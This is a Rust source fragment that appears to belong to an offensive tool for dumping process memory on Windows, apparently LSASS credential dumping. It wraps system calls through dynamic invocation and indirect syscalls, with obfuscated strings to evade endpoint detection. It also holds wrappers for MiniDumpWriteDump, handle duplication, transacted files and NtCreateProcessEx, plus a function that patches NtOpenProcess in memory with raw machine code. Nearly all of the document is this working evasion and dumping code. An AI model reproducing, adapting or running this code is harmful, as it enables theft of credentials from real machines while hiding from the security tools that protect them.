            dinvoke::dynamic_invoke!(ntdll,&lc!("NtQuerySystemInformation"),func_ptr,ret,system_information_class,system_information,length,return_length);

            match ret {
                Some(x) => return x,
                None => return -1,
            }
        }
}

 */

fn nt_query_system_information(system_information_class: u32, system_information: PVOID, length: u32, return_length: *mut u32) -> i32 {

    unsafe
        {
            let ret: *mut c_void;
            ret = unwinder::indirect_syscall!(&lc!("NtQuerySystemInformation"), false, system_information_class,system_information,length,return_length);
            ret as i32
        }
}

/*
fn nt_duplicate_object(source_phandle: HANDLE, source_handle:HANDLE, target_phandle: HANDLE, target_handle: *mut HANDLE, desired_access: u32, attributes: u32, options: u32) -> i32 {

    unsafe
        {
            let ret: Option<i32>;
            let func_ptr: NtDuplicateObject;
            let ntdll = dinvoke::get_module_base_address(&lc!("ntdll.dll"));
            dinvoke::dynamic_invoke!(ntdll,&lc!("NtDuplicateObject"),func_ptr,ret,source_phandle,source_handle,target_phandle,target_handle,desired_access,attributes,options);

            match ret {
                Some(x) => return x,
                None => return -1,
            }
        }
}
 */

fn nt_duplicate_object(source_phandle: HANDLE, source_handle:HANDLE, target_phandle: HANDLE, target_handle: *mut HANDLE, desired_access: u32, attributes: u32, options: u32) -> i32 {

    unsafe
        {
            let p_source_phandle: *mut c_void = std::mem::transmute(source_phandle);
            let p_source_handle: *mut c_void = std::mem::transmute(source_handle);
            let p_target_phandle: *mut c_void = std::mem::transmute(target_phandle);
            let ret = unwinder::indirect_syscall!(&lc!("NtDuplicateObject"),false,p_source_phandle,p_source_handle,p_target_phandle,target_handle,desired_access,attributes,options);

            ret as i32
        }
}

/*
fn nt_query_object(handle: HANDLE, object_information_class: u32, object_information: PVOID, length: u32, return_length: *mut u32) -> i32 {

    unsafe
        {
            let ret: Option<i32>;
            let func_ptr: NtQueryObject;
            let ntdll = dinvoke::get_module_base_address(&lc!("ntdll.dll"));
            dinvoke::dynamic_invoke!(ntdll,&lc!("NtQueryObject"),func_ptr,ret,handle,object_information_class,object_information,length,return_length);

            match ret {
                Some(x) => return x,
                None => return -1,
            }
        }
}
 */

fn nt_query_object(handle: HANDLE, object_information_class: u32, object_information: PVOID, length: u32, return_length: *mut u32) -> i32 {

    unsafe
        {
            let p_handle: *mut c_void = std::mem::transmute(handle);
            let ret = unwinder::indirect_syscall!(&lc!("NtQueryObject"),false, p_handle,object_information_class,object_information,length,return_length);
            ret as i32
        }
}

/*
fn query_full_process_image_name(process_handle: HANDLE, flags: u32, name: *mut u16, size: *mut u32) -> i32 {

    unsafe
        {
            let ret: Option<i32>;
            let func_ptr: QueryFullProcessImageNameW;
            let kernel32 = dinvoke::get_module_base_address(&lc!("kernel32.dll"));
            dinvoke::dynamic_invoke!(kernel32,&lc!("QueryFullProcessImageNameW"),func_ptr,ret,process_handle,flags,name,size);

            match ret {
                Some(x) => return x,
                None => return -1,
            }
        }
}
 */

fn query_full_process_image_name(process_handle: HANDLE, flags: u32, name: *mut u16, size: *mut u32) -> i32 {

    unsafe
        {
            let ret;
            let kernel32 = dinvoke::get_module_base_address(&lc!("kernel32.dll"));
            let qfpinw = dinvoke::get_function_address(kernel32, &lc!("QueryFullProcessImageNameW"));
            let p_process: *mut c_void = std::mem::transmute(process_handle);

            ret = unwinder::call_function!(qfpinw,false,p_process,flags,name,size);
            ret as i32
        }
}

fn load_library_a(module: &str) -> Result<isize, String> {

    unsafe
        {

            let module_base_address = dinvoke::get_module_base_address(&lc!("kernel32.dll"));
            let result;
            if module_base_address != 0
            {
                let function_address = dinvoke::get_function_address(module_base_address, &lc!("LoadLibraryA"));

                if function_address != 0
                {
                    let function_ptr: LoadLibraryA = std::mem::transmute(function_address);
                    let name = CString::new(module.to_string()).expect("CString::new failed");
                    let function_name = PSTR{0: name.as_ptr() as *mut u8};

                    result = function_ptr(function_name.0);
                }
                else
                {
                    return Err(lc!("[x] Error obtaining LoadLibraryA address."));
                }
            }
            else
            {
                return Err(lc!("[x] Error obtaining kernel32.dll base address."));
            }

            Ok(result as isize)
        }

}



fn create_transaction(attributes: *mut SECURITY_ATTRIBUTES,uow: *mut GUID, options: u32, isolation_level: u32, isolation_flags: u32, timeout: u32, description: *mut u16) -> HANDLE {

    unsafe
        {
            let ret: Option<HANDLE>;
            let func_ptr: CreateTransaction;
            let ktmv = load_library_a(&lc!("KtmW32.dll")).unwrap();
            dinvoke::dynamic_invoke!(ktmv as usize,&lc!("CreateTransaction"),func_ptr,ret,attributes,uow,options,isolation_level,isolation_flags,timeout,description);

            match ret {
                Some(x) => return x,
                None => return HANDLE { 0: 0 } ,
            }
        }
}

fn create_file_transacted(name: *mut u8, access: u32, mode: u32, attributes: *const SECURITY_ATTRIBUTES, disposition: u32, flags: u32, template: HANDLE, transaction: HANDLE, version: *const u32, extended: PVOID) -> HANDLE {

    unsafe
        {
            let ret: Option<HANDLE>;
            let func_ptr: CreateFileTransactedA;
            let kernel32 = dinvoke::get_module_base_address(&lc!("kernel32.dll"));
            dinvoke::dynamic_invoke!(kernel32,&lc!("CreateFileTransactedW"),func_ptr,ret,name,access,mode,attributes,disposition,flags,template,transaction,version,extended);

            match ret {
                Some(x) => return x,
                None => return HANDLE { 0: 0 } ,
            }
        }
}


fn nt_create_process_ex(phandle: *mut HANDLE, desired_access: u32, object_attributes: *mut OBJECT_ATTRIBUTES, parent_handle: HANDLE, flags: u32, section_handle: HANDLE, debug_port: HANDLE, exception_port: HANDLE, in_job: u32) -> i32 {

    unsafe
        {
            let p_parent_handle: *mut c_void = std::mem::transmute(parent_handle);
            let p_section_handle: *mut c_void = std::mem::transmute(section_handle);
            let p_debug_port: *mut c_void = std::mem::transmute(debug_port);
            let p_exception_port: *mut c_void = std::mem::transmute(exception_port);
            let ret = unwinder::indirect_syscall!(&lc!("NtCreateProcessEx"),false,phandle,desired_access,object_attributes,p_parent_handle,flags,p_section_handle,p_debug_port,p_exception_port,in_job);
            ret as i32
        }
}


fn mini_dump_write_dump (process: HANDLE, process_id: u32, file: HANDLE, dump_type: u32, exception: *mut MINIDUMP_EXCEPTION_INFORMATION, stream: *mut MINIDUMP_USER_STREAM_INFORMATION, callback: *mut MINIDUMP_CALLBACK_INFORMATION) -> i32 {

    unsafe
        {
            let ret;
            //let func_ptr: MiniDumpWriteDump;
            let dbg = load_library_a(&lc!("Dbgcore.dll")).unwrap();
            //dinvoke::dynamic_invoke!(dbg as usize,&lc!("MiniDumpWriteDump"),func_ptr,ret,process,process_id,file,dump_type,exception,stream,callback);
            let mini_dump = dinvoke::get_function_address(dbg as usize, &lc!("MiniDumpWriteDump"));
            let p_process: *mut c_void = std::mem::transmute(process);
            let p_file: *mut c_void = std::mem::transmute(file);
            ret = unwinder::call_function!(mini_dump,false,p_process,process_id,p_file,dump_type,exception,stream,callback);
            return ret as i32;
            /*
            match ret {
                Some(x) => return x,
                None => return 0,
            }

             */
        }
}

fn create_file_mapping (file: HANDLE, attributes: *const SECURITY_ATTRIBUTES, protect: u32, max_size_high: u32, max_size_low: u32, name: *mut u8) -> HANDLE {

    unsafe
        {
            let ret: Option<HANDLE>;
            let func_ptr: CreateFileMapping;
            let kernel32 = dinvoke::get_module_base_address(&lc!("kernel32.dll"));
            dinvoke::dynamic_invoke!(kernel32,&lc!("CreateFileMappingW"),func_ptr,ret,file,attributes,protect,max_size_high,max_size_low,name);

            match ret {
                Some(x) => return x,
                None => return HANDLE { 0: 0 } ,
            }
        }
}

fn set_handle_information (handle: HANDLE, mask: u32, flags: u32) -> i32 {
    unsafe
        {
            let ret;
            let func_ptr: SetHandleInformation;
            let kernel32 = dinvoke::get_module_base_address(&lc!("kernel32.dll"));
            dinvoke::dynamic_invoke!(kernel32,&lc!("SetHandleInformation"),func_ptr,ret,handle,mask,flags);

            match ret {
                Some(x) if x != 0 => x,
                _ => 0,
            }
        }
}

fn replace_ntopenprocess (leaked_handle: HANDLE, old_code: PVOID, old_code_size: *mut i32) {

    let mut old_protection: u32 = 0;
    let mut old_protection_2: u32 = 0;
    /*
		mov QWORD [rcx], 0xffff
		xor rax, rax
		ret
	*/
    let mut replaced_func: [u8; 11] = [0x48, 0xC7, 0x01, 0xFF, 0xFF, 0x00, 0x00, 0x48, 0x31, 0xC0, 0xC3];

    unsafe
        {

            let module_base_address = dinvoke::get_module_base_address(&lc!("ntdll.dll"));
            if module_base_address != 0
            {
                let function_address = dinvoke::get_function_address(module_base_address, &lc!("NtOpenProcess"));

                if function_address != 0
                {
                    *old_code_size = replaced_func.len() as i32; // For the variable passed
                    let mut replaced_func_size: i32 = replaced_func.len() as i32; // for our local scope
                    let replaced_func_size_ptr: PVOID = std::mem::transmute(&replaced_func_size);
                    std::ptr::copy_nonoverlapping(function_address as *const usize, old_code as *mut usize, replaced_func.len());
                    let src_ptr = &leaked_handle as *const HANDLE as *const u8;
                    let dst_ptr = replaced_func.as_mut_ptr().add(3);
                    std::ptr::copy_nonoverlapping(src_ptr, dst_ptr, 2);
                    let handle = HANDLE {0 : -1};
                    let mut ptr_function_address = std::mem::transmute(&function_address);

                    let ret: i32 = dinvoke::nt_protect_virtual_memory(handle, ptr_function_address, replaced_func_size_ptr as *mut usize, PAGE_EXECUTE_READWRITE, &mut old_protection);
                    if ret != 0 {
                        println!("{}",&lc!("[-] NtProtectVirtualMemory Failed"));
                        return;
                    }

                    std::ptr::copy_nonoverlapping(replaced_func.as_mut_ptr(), function_address as *mut u8, replaced_func.len());

                    let ret: i32 = dinvoke::nt_protect_virtual_memory(handle, ptr_function_address, replaced_func_size_ptr as *mut usize, old_protection, &mut old_protection_2);
                    if ret != 0 {
                        println!("{}",&lc!("[-] NtProtectVirtualMemory2 Failed"));
                        return;
                    }


                }
                else
                {
                    println!("{}",&lc!("[x] Error obtaining NtOpenProcess address."));
                    return;
                }
            }
            else
            {
                println!("{}",&lc!("[x] Error obtaining ntdll.dll base address."));
                return;
            }

        }
        return;
}